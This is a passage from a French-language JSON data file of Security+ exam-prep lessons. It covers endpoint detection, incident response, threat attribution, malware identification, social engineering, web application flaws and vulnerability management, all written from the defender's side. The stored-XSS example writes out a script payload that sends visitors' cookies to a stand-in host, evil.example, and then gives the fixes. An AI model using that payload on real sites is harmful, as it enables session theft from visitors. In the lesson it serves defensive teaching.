        "title": "NIST SP 800-83 Rev. 1 : guide de prévention et de traitement des incidents logiciels malveillants",
        "url": "https://csrc.nist.gov/pubs/sp/800/83/r1/final"
      }
    ],
    "learn": [
      {
        "body": [
          "L'EDR demande « que vient de faire ce processus ? » — relations parent-enfant, lignes de commande, sortie réseau. Rundll32 chargeant une DLL depuis Téléchargements avec trafic sortant est une technique living-off-the-land qu'aucune explication d'utilisateur ne renverse. Quand l'agent lui-même est altéré — service désactivé, journaux effacés — ce n'est pas un bug ; isolez immédiatement.",
          "L'EDR est une configuration par plateforme, pas un contrôle unique : les charges serveur exigent leurs politiques d'analyse mémoire et comportementale, testées par émulation d'adversaire. Et quand l'attaquant possède l'admin local, les journaux locaux ne sont pas le système de référence — la transmission en temps réel au SIEM préserve les preuves.",
          "Les trous de couverture sont des constats sur le contrôle, pas sur l'utilisateur : un DLP qui ne s'est pas déclenché sur un envoi navigateur signifie que le périmètre ou la santé de l'agent a échoué. Vérifiez périmètre et santé avant de blâmer qui que ce soit."
        ],
        "heading": "EDR : faire confiance à la télémétrie, isoler sur la technique"
      },
      {
        "body": [
          "Le NAC filtre sur identité plus santé : corrigé, conforme, authentifié. Le profilage sans agent par empreinte donne aux appareils non gérables — capteurs, caméras, BYOD — un domicile segmenté au lieu d'une confiance aveugle. Les boucles de quarantaine sont en général des décalages de télémétrie : validez ce que le contrôle de santé mesure vraiment avant de contourner.",
          "Les réseaux invités sont non fiables par définition : le contrôle qui compte est l'isolation — VLAN séparé, isolation des clients, aucune route d'entreprise — pas la force du portail captif. Un testeur pivotant de l'invité vers le LAN d'entreprise signifie que la segmentation a échoué, pas l'inscription.",
          "Le DLP meurt le jour où il bloque définitivement le travail légitime. Réglez les motifs, délimitez étroitement les exceptions avec approbation — le flux de contrats du juridique, pas tout le département — car un contrôle contourné ne protège rien."
        ],
        "heading": "NAC et DLP : appliquer, sans arrêter le métier"
      },
      {
        "body": [
          "Le cycle de vie d'identité tourne sur le système RH de référence : arrivée, mobilité, départ, modèles par rôle et révocation le jour même. Les tableurs manuels sont là où naissent les comptes orphelins — et les comptes privilégiés orphelins sont une persistance d'attaquant. Les vieux comptes de service se délimitent, se remplacent par des identités gérées au moindre privilège et se retirent avec fenêtre de retour arrière.",
          "L'accès privilégié est en coffre, juste-à-temps, enregistré en session, et break-glass seulement sous double contrôle avec rotation obligatoire ensuite. L'enregistrement est la moitié responsabilité de l'élévation ; le sauter « pour la vitesse » transforme le JIT en privilège permanent avec des étapes en plus.",
          "Automatisez d'abord le travail à haut volume et faible jugement — triage d'hameçonnage, enrichissement, blocage d'IoC — et faites graduer les nouveaux playbooks d'alerte seule à humain dans la boucle à autonome selon le rayon d'impact. La remédiation entièrement automatique dès le premier jour transforme le premier faux positif en panne que vous avez causée."
        ],
        "heading": "Exploitation d'identité et discipline d'automatisation"
      }
    ],
    "overview": [
      "Les outils ne sécurisent rien — les outils exploités, si. Un EDR que personne ne règle, un NAC qui met les mauvais portables en quarantaine, un DLP qui bloque le juridique jusqu'à exiger son retrait : chaque contrôle de cette leçon est puissant et chacun échoue mal configuré, mal délimité ou cru aveuglément. Les scénarios portent sur l'exploitation de la pile, pas son achat.",
      "Cette leçon couvre le triage EDR et la réponse à l'altération, les décisions NAC et d'accès réseau, le réglage DLP, le cycle de vie d'identité et l'accès privilégié, et la discipline d'automatisation qui empêche SOAR de devenir une machine à pannes."
    ]
  },
  "secplus-ir-scenarios": {
    "cheatSheet": [
      [
        "Premier geste",
        "Déclarer, délimiter, communications hors bande — puis agir"
      ],
      [
        "Ordre de volatilité",
        "RAM/état réseau → disque → journaux"
      ],
      [
        "Chaîne de garde",
        "Manipulateurs documentés ; aucun dossier partagé"
      ],
      [
        "Conservation judiciaire",
        "Suspend les purges ; la spoliation est pire que la violation"
      ],
      [
        "Ordre rançongiciel",
        "Confiner → éradiquer (préserver les preuves) → restaurer"
      ],
      [
        "Ordre de restauration",
        "Identité/infra d'abord, puis applications métier"
      ],
      [
        "Confinement cloud",
        "Révoquer sessions/clés, tout-refuser, instantané"
      ],
      [
        "Salle de crise",
        "Un commandant, rôles définis, scribe, observateurs en écoute"
      ],
      [
        "Communications externes",
        "Déclaration d'attente via juridique ; jamais nier non vérifié"
      ],
      [
        "Notification",
        "Horloge dès la découverte ; en parallèle de l'enquête"
      ],
      [
        "Valeur de l'exercice sur table",
        "Teste gens et plan : communications, rôles, autorités"
      ],
      [
        "Enseignements",
        "Sans blâme, propriétaire + date + vérification par élément"
      ],
      [
        "Métriques IR",
        "MTTD/MTTR jusqu'à reprise complète ; causes répétées"
      ],
      [
        "Préparation forensique",
        "Journalisation centralisée testée avant d'en avoir besoin"
      ]
    ],
    "examples": [
      {
        "code": "Préparation        EDR déployé, plan IR, liste de contacts\nDétection/Analyse  Alerte SIEM : renommages massifs sur FS01\nConfinement        isoler FS01, désactiver le compte compromis\nÉradication        retirer le malware, fermer l'exposition RDP\nReprise            restaurer depuis sauvegarde hors ligne, surveiller\nEnseignements      MFA sur RDP ; mettre à jour le playbook",
        "explanation": "SP 800-61r3 relie maintenant ces activités aux fonctions CSF 2.0, mais l'ordre de travail dans un incident reste le même.",
        "title": "Phases NIST de réponse aux incidents sur un cas"
      }
    ],
    "further_reading": [
      {
        "title": "NIST SP 800-61 Rev. 2 : guide de traitement des incidents de sécurité informatique",
        "url": "https://csrc.nist.gov/pubs/sp/800/61/r2/final"
      },
      {
        "title": "NIST SP 800-86 : guide d'intégration des techniques forensiques à la réponse aux incidents",
        "url": "https://csrc.nist.gov/pubs/sp/800/86/final"
      },
      {
        "title": "CISA — avis de cybersécurité",
        "url": "https://www.cisa.gov/news-events/cybersecurity-advisories"
      }
    ],
    "learn": [
      {
        "body": [
          "Le premier geste de tout incident est la délimitation : combien, jusqu'où, patient zéro, le vecteur. Réimager avant de délimiter détruit les preuves sans arrêter la propagation — vous réimagerez les mêmes machines deux fois. Déclarez l'incident, rassemblez l'équipe, établissez des communications hors bande, puis agissez.",
          "La manipulation des preuves commence à la minute un : capturez les données volatiles par ordre de volatilité — mémoire et état réseau avant disque — car un rootkit vit en RAM et une machine éteinte est une impasse. Empreinte à l'acquisition, documentez chaque manipulateur, gardez les images hors des dossiers partagés : la chaîne de garde rend les preuves admissibles.",
          "Forensique et métier ne sont pas ennemis quand le plan précède l'incident : imagez le portable du directeur financier, donnez un prêt, la présentation a lieu à l'heure. Les conservations judiciaires priment sur les calendriers de rétention — les purges automatiques pendant une enquête sont de la spoliation."
        ],
        "heading": "Délimiter d'abord, préserver en avançant"
      },
      {
        "body": [
          "Le confinement arrête l'hémorragie : isolez les hôtes touchés maintenant, sans éteindre encore — les preuves en mémoire meurent avec l'alimentation. Le confinement court terme achète du temps ; le long terme, ce sont des corrections durcies en exploitation. L'éradication doit être vérifiée avant la reprise, ou vous restaurez dans la même vulnérabilité.",
          "Le confinement cloud vise l'identité, pas les hôtes : révoquez sessions et clés, attachez des politiques tout-refuser, instantanés des ressources pour la forensique avant de terminer quoi que ce soit. Les réflexes sur site appliqués au cloud manquent le vrai plan de contrôle.",
          "L'ordre des opérations rançongiciel est fixe : confiner, préserver les preuves pendant l'éradication, puis restaurer depuis des sauvegardes connues bonnes dans la bonne séquence — identité et infrastructure centrale avant applications métier. Payer la rançon et restaurer tôt sont des décisions métier et juridiques, jamais des raccourcis techniques."
        ],
        "heading": "Confiner selon l'environnement où vous êtes"
      },
      {
        "body": [
          "Les incidents se gèrent, ne se réunissent pas : un commandant d'incident, des rôles définis — opérations, communications, liaison juridique, scribe — et des observateurs en écoute seule. La chronologie du scribe est le registre juridique, la preuve de notification et l'entrée des enseignements ; écrire est le vrai travail.",
          "La communication externe passe par le juridique avec une déclaration d'attente : reconnaissez promptement l'enquête, ne niez jamais ce que vous n'avez pas vérifié. Les horloges de notification de violation démarrent à la découverte et n'attendent pas une enquête complète.",
          "Les enseignements sont une phase, pas une réunion : sans blâme par règle, centrés sur les systèmes pas les gens, chaque recommandation avec propriétaire, échéance et vérification. Le même vecteur réussissant deux fois signifie que la revue a échoué — suivez-le."
        ],
        "heading": "Commander, communiquer et vraiment apprendre"
      }
    ],
    "overview": [
      "La réponse aux incidents est le domaine le plus dur de l'examen parce que c'est la phase la plus dure du métier : décisions avec information incomplète, horloge qui tourne, parties prenantes tirant en sens opposés. Les scénarios de cette leçon parcourent le cycle de vie NIST complet — préparation à enseignements tirés — tel qu'il se déroule vraiment, y compris ce que personne ne met dans le playbook : le PDG qui veut discuter avec les attaquants, la conférence de 40 personnes où rien ne se décide, le scribe qui arrête de prendre des notes.",
      "Cette leçon couvre la délimitation avant l'action, la manipulation des preuves et la chaîne de garde, les stratégies de confinement y compris cloud, la tension forensique contre métier, les devoirs juridiques et de notification, la structure de commandement et le travail post-incident qui décide si cela se reproduira."
    ]
  },
  "secplus-threat-scenarios": {
    "cheatSheet": [
      [
        "Signaux d'attribution",
        "Durée de présence + outillage + objectifs"
      ],
      [
        "APT contre rançongiciel",
        "Vol lent et silencieux contre extorsion bruyante et rapide"
      ],
      [
        "Indice d'initié",
        "Journaux d'accès, pas de malware"
      ],
      [
        "Règle du chemin le plus facile",
        "Les attaquants prennent le vecteur le moins cher"
      ],
      [
        "Défense BEC",
        "Vérifier hors bande les coordonnées de paiement changées"
      ],
      [
        "Accès fournisseur",
        "Juste-à-temps, délimité, expirant — jamais permanent"
      ],
      [
        "Chaîne d'approvisionnement",
        "Confiner l'accès fournisseur, vérifier hors bande"
      ],
      [
        "LOLBins",
        "Aucun binaire = détection comportementale"
      ],
      [
        "Courtiers d'accès",
        "Défendre l'accès initial, pas que le rançongiciel"
      ],
      [
        "Cible du smishing",
        "La personne ; réponse à toute la flotte"
      ],
      [
        "Réponse typosquat",
        "Retrait + réinitialisations + avertissement + variantes"
      ],
      [
        "Réseaux de fusion",
        "Isoler jusqu'à atteindre les références"
      ]
    ],
    "examples": [
      {
        "code": "Signes                                              Attaque\n--------------------------------------------------  ----------------------\nBeaucoup de comptes, un mot de passe commun chacun  Password spraying\nPaires utilisateur/mot de passe violées essayées    Credential stuffing\nUn visiteur suit quelqu'un à une porte à badge      Piggybacking/tailgating\nSite légitime d'un secteur ciblé compromis          Watering hole\nSMS demandant de « vérifier votre compte bancaire » Smishing",
        "explanation": "La plupart des questions de scénario décrivent des symptômes. Apprenez le signe distinctif de chaque attaque, comme un mot de passe sur beaucoup de comptes pour le spraying.",
        "title": "Nommer l'attaque à ses signes"
      }
    ],
    "further_reading": [
      {
        "title": "MITRE ATT&CK — groupes",
        "url": "https://attack.mitre.org/groups/"
      },
      {
        "title": "MITRE ATT&CK — campagnes",
        "url": "https://attack.mitre.org/campaigns/"
      },
      {
        "title": "The DFIR Report",
        "url": "https://thedfirreport.com/"
      }
    ],
    "learn": [
      {
        "body": [
          "L'attribution part de trois signaux : combien de temps ils sont restés, la sophistication de leur outillage, ce qu'ils voulaient. Onze mois de vol lent de propriété intellectuelle avec outils personnalisés et sans note de rançon, c'est de l'espionnage ; une double extorsion bruyante et rapide, de la cybercriminalité. Les deux peuvent frapper la même semaine et rester des acteurs différents — le calendrier est le signal d'attribution le plus faible qui soit.",
          "Les initiés laissent des journaux d'accès plutôt que du malware : identifiants autorisés à des heures bizarres, données touchées sans projet correspondant, aucun e-mail d'hameçonnage à trouver. Quand la piste technique est vide mais pas la piste d'accès, testez le vecteur humain avant le technique.",
          "Les hacktivistes veulent un public, pas des actifs : la défiguration est bruyante par conception. Les groupes de rançongiciel veulent de l'argent vite. Les États-nations veulent persistance et silence. Adaptez la réponse au motif — un graffiti n'exige pas une réponse complète de violation de données, et un wiper ne négocie pas."
        ],
        "heading": "Attribution : présence, outillage et objectifs"
      },
      {
        "body": [
          "Les attaquants prennent le chemin le plus facile : RDP exposé avec identifiants faibles n'a pas besoin d'hameçonnage, une boîte fournisseur détournée n'a pas besoin d'exploit, une clé USB étiquetée sur le parking n'a pas besoin de zero-day. La forensique doit identifier le vecteur réel, car corriger le mauvais laisse la vraie porte ouverte.",
          "Les relations de confiance sont une surface d'attaque : VPN fournisseurs, octrois OAuth, canaux de mise à jour partagés. La correction structurelle est toujours la même — remplacer la confiance permanente par un accès temporaire, délimité et expirant. Un fournisseur qui a besoin de support reçoit un accès juste-à-temps, pas un tunnel permanent.",
          "Les techniques living-off-the-land (PowerShell, WMI, services cloud légitimes) défont les défenses par fichiers en n'ayant aucun fichier à trouver. Quand les preuves ne montrent aucun binaire, la détection passe au comportement : journalisation des lignes de commande, arbres de processus, détection d'anomalies."
        ],
        "heading": "Accès initial : trouver la vraie porte"
      },
      {
        "body": [
          "Les attaques modernes sont des chaînes d'approvisionnement : les courtiers d'accès initial vendent des points d'appui, les affiliés déploient le rançongiciel, et les deux peuvent ne jamais se rencontrer. Défendre seulement la phase rançongiciel manque le modèle économique — tuer l'accès initial (hameçonnage, services exposés, comptes valides) affame toute la chaîne.",
          "La compromission de chaîne d'approvisionnement inverse la confiance : la mise à jour signée, le VPN du fournisseur, le service géré. Quand plusieurs clients tombent le même jour avec un fournisseur commun, confinez d'abord l'accès du fournisseur et vérifiez hors bande — le canal compromis ne peut pas être le canal de vérification.",
          "Fusions, acquisitions et connexions « temporaires » sont des vecteurs d'attaque avec paperasse : les réseaux acquis sans vos références doivent rester isolés derrière des contrôles stricts jusqu'à atteindre vos normes. Les connexions plates « temporaires » deviennent permanentes sans aucun de vos contrôles."
        ],
        "heading": "Des écosystèmes, pas des loups solitaires"
      }
    ],
    "overview": [
      "Les menaces n'arrivent pas étiquetées. Les scénarios de cette leçon sont les décisions qu'un défenseur prend vraiment quand les preuves sont partielles : deux incidents la même semaine — un acteur ou deux ? Des identifiants utilisés depuis une IP étrangère sans malware en vue — quel vecteur poursuivre ? La mise à jour d'un fournisseur de confiance devient malveillante du jour au lendemain. La mauvaise attribution envoie la réponse sur la mauvaise route, et le mauvais vecteur laisse la vraie porte ouverte.",
      "Cette leçon couvre le profilage des acteurs (APT contre cybercriminalité contre initié contre hacktiviste), l'identification de l'accès initial (services exposés, relations de confiance, supports physiques, chaîne d'approvisionnement) et les corrections structurelles qui suppriment des classes entières d'attaques — segmentation réseau pour fournisseurs, MFA pour accès distant, discipline de ne jamais fusionner des incidents sur le seul calendrier."
    ]
  },
  "secplus-malware-scenarios": {
    "cheatSheet": [
      [
        "Ver",
        "S'auto-propage : confiner à la couche réseau"
      ],
      [
        "Sans fichier",
        "RAM seulement : forensique mémoire + EDR comportemental"
      ],
      [
        "Indice RAT",
        "Comportement interactif = opérateur vivant"
      ],
      [
        "Rootkit",
        "L'OS ment : démarrer depuis un support connu bon"
      ],
      [
        "Double extorsion",
        "Données volées d'abord : payer n'achète rien"
      ],
      [
        "Wiper contre rançongiciel",
        "Aucun canal de communication = destruction"
      ],
      [
        "Réinfection",
        "Vecteur encore vivant : le tuer d'abord"
      ],
      [
        "Keylogger terminal partagé",
        "Chaque identifiant tapé brûlé"
      ],
      [
        "Cible sauvegardes",
        "Air-gapped/immuable, identifiants séparés"
      ],
      [
        "Polymorphe",
        "Juger le comportement, pas les octets"
      ],
      [
        "Déchiffreur public",
        "Vérifier No More Ransom avant de payer"
      ],
      [
        "Compromission IoT",
        "Segmenter : VLAN dédié, trafic minimal"
      ]
    ],
    "examples": [
      {
        "code": "Comportement                                      Type\n------------------------------------------------  -----------\nSe propage seul sur le réseau                     Ver\nRessemble à une application utile, cache une charge Cheval de Troie\nChiffre les fichiers, exige un paiement           Rançongiciel\nNe tourne que si une condition est remplie        Bombe logique\nSe cache et donne un accès admin persistant       Rootkit\nEnregistre les frappes                            Keylogger",
        "explanation": "L'auto-propagation sans action d'utilisateur est la différence clé entre un ver et un virus.",
        "title": "Types de malware par comportement"
      }
    ],
    "further_reading": [
      {
        "title": "MITRE ATT&CK — logiciels",
        "url": "https://attack.mitre.org/software/"
      },
      {
        "title": "MalwareBazaar — abuse.ch",
        "url": "https://bazaar.abuse.ch/"
      },
      {
        "title": "CISA — guide Stop Ransomware",
        "url": "https://www.cisa.gov/stopransomware/ransomware-guide"
      }
    ],
    "learn": [
      {
        "body": [
          "L'auto-propagation sans action d'utilisateur est un ver : la réponse est une action réseau (segmentation) avant une action hôte, car nettoyer des hôtes sur réseau plat ne fait que les réinfecter. Un comportement malveillant sans fichier sur disque est sans fichier : l'antivirus par signatures n'a rien à trouver, la réponse est forensique mémoire plus EDR comportemental.",
          "Un comportement interactif — fenêtres qui bougent, fichiers parcourus dans un ordre bizarre — signifie un RAT avec opérateur vivant, pas un malware automatisé. Isolation plus capture mémoire, et chaque identifiant tapé sur cet hôte est brûlé. Les souches polymorphes qui changent à chaque infection défont les signatures statiques par conception : jugez ce que le code fait, pas son apparence.",
          "La persistance sous l'OS (firmware, bootkits) survit à chaque réinstallation : quand le nettoyage échoue à répétition, la correction est reflash depuis un support de confiance ou remplacement matériel. Les outils tournant sur un OS compromis peuvent mentir — la confiance doit venir de l'extérieur de l'environnement compromis."
        ],
        "heading": "Identifier par comportement, pas par signatures"
      },
      {
        "body": [
          "La double extorsion défait la défense « nous avons des sauvegardes » : les données ont été volées avant d'être chiffrées, et payer ne les dévole pas. La réponse est restauration plus processus juridique et de notification — jamais le paiement comme plan. Un portefeuille sans mécanisme d'identification ni canal de communication est un wiper déguisé : aucune voie de reprise, ne payez pas.",
          "Le rançongiciel chasse les sauvegardes d'abord : un serveur de sauvegarde joint au domaine et joignable n'est qu'une cible de plus. « Hors ligne » doit signifier vraiment isolé — air-gapped ou immuable, identifiants séparés. Et vérifiez les déchiffreurs publics avant de payer ou reconstruire ; un déchiffrement gratuit et testé bat les deux.",
          "Payer vous marque comme prêt à payer et finance la prochaine attaque. La négociation directe par les dirigeants crée une exposition juridique (risque de sanctions) et de pires conditions — routez tout contact par le conseil et le cabinet IR."
        ],
        "heading": "Rançongiciel : la réalité de l'extorsion"
      },
      {
        "body": [
          "Les vecteurs partagés exigent des réponses dans tout le parc : un keylogger sur terminal partagé brûle chaque identifiant tapé là ; un adware livré partout est un incident d'exfiltration de données, pas un ticket de nuisance. Délimitez la réponse au rayon d'impact, pas à la machine unique.",
          "La réinfection signifie que le vecteur vit encore : une clé USB partagée à charge autorun, un installateur trojanisé encore en usage. Nettoyez le vecteur avant les hôtes — passer la serpillière robinet ouvert ne fait qu'inonder encore. Et synchronisez vos défenses sur le timing adverse : les attaques de week-end férié supposent des équipes squelettes.",
          "Les appareils non corrigeables et non gérés (caméras IoT, terminaux legacy) deviennent infrastructure d'attaquant : quand le firmware ne peut pas être corrigé, la segmentation est la mesure compensatoire. Isolez-les sur des VLAN dédiés avec seulement le trafic requis autorisé."
        ],
        "heading": "Confinement par type de malware"
      }
    ],
    "overview": [
      "Le malware s'annonce par son comportement, pas par son nom. Les scénarios de cette leçon sont les identifications qu'un analyste fait vraiment : un ver qui n'a besoin d'aucun utilisateur, un RAT avec un humain derrière, un rootkit qui fait mentir chaque outil, un rançongiciel qui a déjà volé les données avant de chiffrer. La bonne identification pilote la bonne réponse — et la mauvaise gaspille la réponse sur la mauvaise couche.",
      "Cette leçon couvre l'identification du malware par comportement (vers, sans fichier, RAT, rootkits, keyloggers, chevaux de Troie, spyware), les variantes de rançongiciel et la réalité de la double extorsion, la persistance sous l'OS et les choix de confinement que chaque type exige — segmentation réseau pour les vers, forensique mémoire pour le sans-fichier, reconstruction depuis l'or pour les rootkits."
    ]
  },
  "secplus-social-web-scenarios": {
    "cheatSheet": [
      [
        "Ciblé/whaling",
        "Vérifier par canal de confiance, jamais le message"
      ],
      [
        "Prétexte",
        "Faits publics ≠ authentification"
      ],
      [
        "Codes MFA",
        "Jamais dits à voix haute, jamais"
      ],
      [
        "Silence du gestionnaire de mots de passe",
        "Signal d'hameçonnage : fermer l'onglet"
      ],
      [
        "Spraying",
        "MFA + limitation comportementale, pas verrouillages"
      ],
      [
        "Énumération",
        "Erreurs ambiguës + limitation"
      ],
      [
        "XSS stocké",
        "Encoder la sortie + cookies HttpOnly"
      ],
      [
        "IDOR",
        "Contrôle de propriété côté serveur à chaque récupération"
      ],
      [
        "XXE/SSRF",
        "Désactiver les entités externes"
      ],
      [
        "Condition de course",
        "Atomicité côté serveur"
      ],
      [
        "Envois",
        "Validation de contenu, hors racine Web"
      ],
      [
        "CSRF",
        "POST + jetons anti-CSRF sur les mutations"
      ]
    ],
    "examples": [
      {
        "code": "Commentaire enregistré :  <script>fetch('//evil.example/c?'+document.cookie)</script>\nLe navigateur de chaque visiteur l'exécute et envoie son cookie.\n\nCorrections :\n- Encoder la sortie : &lt;script&gt; s'affiche, ne s'exécute pas\n- Content-Security-Policy : script-src 'self'\n- Drapeaux cookie de session : HttpOnly; Secure; SameSite=Lax",
        "explanation": "Le XSS stocké s'exécute pour quiconque voit la page. L'encodage de sortie est la correction principale ; CSP et HttpOnly limitent les dégâts si un passe.",
        "title": "XSS stocké et sa correction"
      }
    ],
    "further_reading": [
      {
        "title": "OWASP Top 10",
        "url": "https://owasp.org/www-project-top-ten/"
      },
      {
        "title": "Série OWASP Cheat Sheet",
        "url": "https://cheatsheetseries.owasp.org/"
      },
      {
        "title": "Anti-Phishing Working Group",
        "url": "https://apwg.org/"
      }
    ],
    "learn": [
      {
        "body": [
          "Chaque attaque sociale fabrique confiance plus urgence : les détails exacts de réunion du conseil dans l'hameçonnage, le numéro d'employé récité au support, le « service fraude » exigeant un virement instantané. La défense est toujours le même geste — terminer le contact et le rétablir par un canal que l'attaquant ne contrôle pas.",
          "Les faits publics ne sont pas une authentification : noms, numéros et noms de managers de LinkedIn rendent le prétexte convaincant mais ne prouvent rien. La vérification du support doit reposer sur des secrets ou des rappels aux numéros au dossier. Et certaines règles doivent être absolues : les codes MFA ne se disent jamais à voix haute, à personne, pour aucune raison.",
          "Les gestionnaires de mots de passe sont des détecteurs d'hameçonnage : le refus de remplissage sur un domaine sosie est le signal. Apprenez au personnel que le silence du gestionnaire plus une URL légèrement fausse font tout le verdict — aucune enquête supplémentaire avant de fermer l'onglet."
        ],
        "heading": "Confiance fabriquée : vérifier hors bande"
      },
      {
        "body": [
          "Le password spraying reste sous les seuils de verrouillage par conception — quelques tentatives par utilisateur sur des milliers d'utilisateurs. Les verrouillages de compte ne l'attraperont pas ; MFA plus limitation comportementale, si. Et tout compte authentifié pendant la fenêtre de spraying est traité comme compromis.",
          "Des messages d'erreur distincts (« utilisateur introuvable » contre « mauvais mot de passe ») sont des oracles d'énumération de comptes alimentant l'hameçonnage ciblé. Le motif sûr : réponses ambiguës (« si un compte existe, nous lui avons écrit ») plus limitation — serviable aux utilisateurs, inutile aux attaquants.",
          "Le credential stuffing utilise de vrais mots de passe d'autres violations : la défense est MFA plus surveillance des corpus de violations, car les mots de passe sont corrects et les verrouillages ne sauveront pas les identifiants réutilisés."
        ],
        "heading": "Attaques d'identifiants : au-delà des verrouillages"
      },
      {
        "body": [
          "L'injection est un échec de frontière code/données : SQL concaténé, saisie reflétée, contenu de ticket non échappé. Les corrections structurelles sont requêtes paramétrées et encodage de sortie — listes noires et échappement sont contournables. Les WAF sont des ralentisseurs, pas des corrections.",
          "Les échecs d'autorisation (IDOR, contrôles de fonction manquants) sont les incidents « connecté mais regardant les données d'autrui » les plus courants : chaque récupération d'objet doit vérifier la propriété côté serveur. Ne faites jamais confiance au paramètre, au champ caché ou au client.",
          "Les actions changeant l'état doivent être POST avec jetons anti-CSRF, les envois validés en contenu et stockés hors racine Web, et les analyseurs XML ne doivent pas résoudre les entités externes. Chacun est un échec de défauts sûrs — la correction rend le comportement sûr par défaut, pas une décision au cas par cas."
        ],
        "heading": "Failles applicatives en incidents"
      }
    ],
    "overview": [
      "L'humain et l'application sont les deux cibles les plus molles, et les attaquants travaillent les deux. Les scénarios de cette leçon sont les jugements que les défenseurs font vraiment : un e-mail parfaitement personnalisé à la directrice financière, un appel au support armé de faits LinkedIn, un formulaire de connexion qui répond « utilisateur introuvable » un peu trop serviablement, un coupon qui s'applique deux fois au double-clic. Chacun associe la technique sociale au contrôle technique qui la défait.",
      "Cette leçon couvre les variantes d'hameçonnage (ciblé, whaling, vishing, smishing, quishing), le prétexte et la vérification au support, les attaques d'identifiants (spraying, stuffing, énumération) et les failles applicatives de classe OWASP en scénarios d'incident — injection, XSS, IDOR, XXE, SSRF, conditions de course et envois non sûrs — avec les corrections structurelles de chacune."
    ]
  },
  "secplus-vuln-scenarios": {
    "cheatSheet": [
      [
        "Constats de bannières",
        "Vérifier par analyse authentifiée"
      ],
      [
        "Identifiants d'analyse morts",
        "Résultats invalides : corriger, relancer"
      ],
      [
        "CVSS contre risque",
        "Gravité ≠ exposition ; KEV départage"
      ],
      [
        "Zero-day",
        "Mesures compensatoires maintenant, correctif à la sortie"
      ],
      [
        "Non corrigeable",
        "Segment + liste blanche + exception datée"
      ],
      [
        "Shadow IT",
        "Quarantaine, identifier, intégrer ou retirer"
      ],
      [
        "Divulgation",
        "Accuser réception, valider, corriger, créditer"
      ],
      [
        "Acceptation du risque",
        "Écrite, signée, limitée dans le temps"
      ],
      [
        "DNS pendant",
        "Supprimer les enregistrements morts ; auditer continuellement"
      ],
      [
        "Secrets codés en dur",
        "Rotation + audit d'usage + analyse CI"
      ],
      [
        "Bucket public + GET",
        "Exposition + accès = violation"
      ],
      [
        "Métriques vulnérabilités",
        "MTTR des critiques exposés, vieillissement"
      ]
    ],
    "examples": [
      {
        "code": "Scanner : « Apache 2.4.49 traversée de chemin (CVE-2021-41773) » sur 10.0.3.7\nVérifier : curl -sI http://10.0.3.7 | grep Server\n           Server: nginx/1.24.0\nRésultat : faux positif (mauvais produit) ; documenter et régler le module",
        "explanation": "Vérifiez avant d'escalader. Enregistrer les faux positifs et pourquoi arrête le même constat de consommer du temps chaque mois.",
        "title": "Valider un constat de scanner"
      }
    ],
    "further_reading": [
      {
        "title": "National Vulnerability Database",
        "url": "https://nvd.nist.gov/"
      },
      {
        "title": "FIRST — Common Vulnerability Scoring System",
        "url": "https://www.first.org/cvss/"
      },
      {
        "title": "FIRST — Exploit Prediction Scoring System (EPSS)",
        "url": "https://www.first.org/epss/"
      }
    ],
    "learn": [
      {
        "body": [
          "Les analyses non authentifiées devinent depuis les bannières ; les authentifiées vérifient depuis les gestionnaires de paquets. Traiter 4 000 correspondances de bannières en constats brûle le trimestre sur des fantômes — vérifiez la méthode de détection avant de rouvrir le travail. Et une analyse dont les identifiants ont expiré en cours est pire qu'aucune analyse : elle rapporte une confiance qu'elle n'a pas.",
          "Les modules périmés signalent des systèmes corrigés ; la détection de version lit mal les corrections rétroportées. La discipline : reproduire le constat avec des données actuelles et authentifiées avant de planifier le travail. Recorriger un système corrigé est du pur gaspillage.",
          "La découverte fait partie de l'analyse : 60 appareils inconnus sur une analyse signifient shadow IT, et les actifs inconnus sont non corrigés. Quarantaine d'abord sur un VLAN de découverte, identification des propriétaires, puis intégration ou retrait."
        ],
        "heading": "Les analyses mentent : vérifier avant de corriger"
      },
      {
        "body": [
          "CVSS mesure la vulnérabilité ; le risque la mesure dans votre environnement. Un 7,5 exposé à Internet avec exploit public prime sur un 9,8 isolé — exposition plus exploitabilité bat le chiffre. Les éléments KEV et la proximité des joyaux de la couronne départagent.",
          "Les zero-days inversent l'ordre : sans correctif, les mesures compensatoires deviennent le correctif — restreindre les interfaces de gestion, déployer des signatures IPS, augmenter la surveillance — puis corriger à l'heure de sortie. Attendre le fournisseur sans protection n'est pas une stratégie.",
          "Les systèmes non corrigeables (appareils médicaux, équipement industriel en fin de vie) reçoivent le traitement standard à chaque fois : segment dédié, trafic en liste blanche seulement, surveillance et exception de risque documentée avec date de revue. « On le remplacera un jour » n'est pas un contrôle."
        ],
        "heading": "Le risque, pas seulement la gravité"
      },
      {
        "body": [
          "La divulgation coordonnée est un contrat : accuser réception promptement, valider, corriger dans la fenêtre, créditer le chercheur. Ignorer un rapporteur de bonne foi transforme un allié en divulgation complète — et publique. Traitez les rapports externes en tests d'intrusion gratuits.",
          "L'acceptation du risque est une décision avec paperasse et expiration : écrite, signée au bon niveau d'autorité, mesures compensatoires et date de revue. Ignorer en silence n'est pas accepter — c'est de la négligence avec un meilleur branding.",
          "Mesurez les résultats, pas l'activité : délai moyen de remédiation des critiques exposés, vieillissement des exceptions, constats répétés. Quand les comptes de tickets fermés ont l'air excellents pendant que le MTTR grimpe, le programme optimise les gains faciles — réancrez le rapport à la direction sur des métriques pondérées par risque."
        ],
        "heading": "Divulgation, primes et mesure honnête"
      }
    ],
    "overview": [
      "La gestion des vulnérabilités est là où la sécurité rencontre le calendrier : chaque correctif rivalise avec la disponibilité, chaque analyse ment un peu, chaque « critique » exige du contexte. Les scénarios de cette leçon sont les décisions qu'un ingénieur sécurité prend vraiment — lequel de 4 000 constats est réel, que faire sans correctif, comment répondre à un chercheur, comment dire si le programme fonctionne vraiment.",
      "Cette leçon couvre l'interprétation des analyses (faux positifs, authentifiée contre non authentifiée, intégrité d'analyse), la priorisation par risque (CVSS contre exposition contre exploitabilité, KEV), la réponse zero-day et systèmes non corrigeables avec mesures compensatoires, la divulgation coordonnée et les bug bounties, et les métriques qui prouvent qu'un programme de vulnérabilités fonctionne."
    ]
  },
  "secplus-cloud-scenarios": {
    "cheatSheet": [
      [
        "Responsabilité partagée",
        "Fournisseur : plateforme ; vous : configuration, identité, données"
      ],
      [
        "Cause de violation cloud n°1",
        "Mauvaise configuration, pas les zero-days"
      ],
      [
        "Dérive IaC",
        "Réconcilier les hotfixes dans le code"
      ],
      [
        "IAM serverless",
        "Moindre privilège par fonction"
      ],
      [
        "Conteneurs",
        "Non-root, base minimale, images signées"
      ],
      [
        "CI Kubernetes",
        "Rôles limités à l'espace de noms, pas cluster-admin"
      ],
      [
        "Service de métadonnées",
        "IMDSv2 (jeton) bat IMDSv1"
      ],
      [
